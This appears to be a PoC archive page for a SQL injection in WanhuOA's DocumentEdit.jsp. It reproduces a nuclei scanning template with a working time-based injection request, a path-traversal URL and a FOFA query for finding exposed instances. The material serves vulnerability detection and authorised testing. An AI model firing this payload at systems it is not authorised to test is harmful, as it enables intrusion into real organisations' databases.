---
title: 'wanhu-documentedit-sqli: WanhuOA DocumentEdit.jsp - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 万户
product: WanhuOA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-documentedit-sqli.yaml
biupoc_url: https://poc.biu.life/ti/G5PY_1-7oMNVJ687UU34C4tcafBTmNgUUjoqA9QTdMx0PwNoZCHKNnBzDxx-W59HhlUxEWzcuxGIsauNluBTJQBOPohfHQd8EwwUvbWRYEw
references:
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E4%B8%87%E6%88%B7OA-DocumentEdit.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/LittleBear4/OA-EXPTOOL/issues/18
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://vuldb.com/?id.252281
---

# wanhu-documentedit-sqli: WanhuOA DocumentEdit.jsp - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/G5PY_1-7oMNVJ687UU34C4tcafBTmNgUUjoqA9QTdMx0PwNoZCHKNnBzDxx-W59HhlUxEWzcuxGIsauNluBTJQBOPohfHQd8EwwUvbWRYEw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WanhuOA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Wanhu OA DocumentEdit.jsp file has a SQL injection vulnerability. An attacker can perform SQL injection into the database by sending a special request package and obtain sensitive information on the server.

## PoC

```yaml
id: wanhu-documentedit-sqli

info:
  name: WanhuOA DocumentEdit.jsp - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    The Wanhu OA DocumentEdit.jsp file has a SQL injection vulnerability. An attacker can perform SQL injection into the database by sending a special request package and obtain sensitive information on the server.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="万户网络-ezOFFICE"
  tags: time-based-sqli,wanhu,sqli,vuln

http:
  - raw:
      - |
        @timeout: 15s
        GET /defaultroot/iWebOfficeSign/OfficeServer.jsp/../../public/iSignatureHTML.jsp/DocumentEdit.jsp?DocumentID=1';WAITFOR%20DELAY%20'0:0:7'-- HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=7'
          - 'status_code == 200'
          - 'contains_all(body, "iSignature", "DoYFSignature")'
        condition: and
# digest: 4b0a00483046022100a6ecaa43f02b4889e0cee0ad3114fdc46957925d780e124cc63d21c797cdc085022100a311ae02361071bf157234de269d1ca83bb7f69bc4c40943603831bdfc5c8dec:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wanhu-documentedit-sqli-wanhuoa-documentedit-jsp-sql-injection.yaml`](../../pocs/2025/2025_wanhu-documentedit-sqli-wanhuoa-documentedit-jsp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wanhu/wanhu-documentedit-sqli.yaml
- https://github.com/J1ezds/Vulnerability-Wiki-page/blob/main/oa/%E4%B8%87%E6%88%B7OA-DocumentEdit.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/oa/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/LittleBear4/OA-EXPTOOL/issues/18
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://vuldb.com/?id.252281
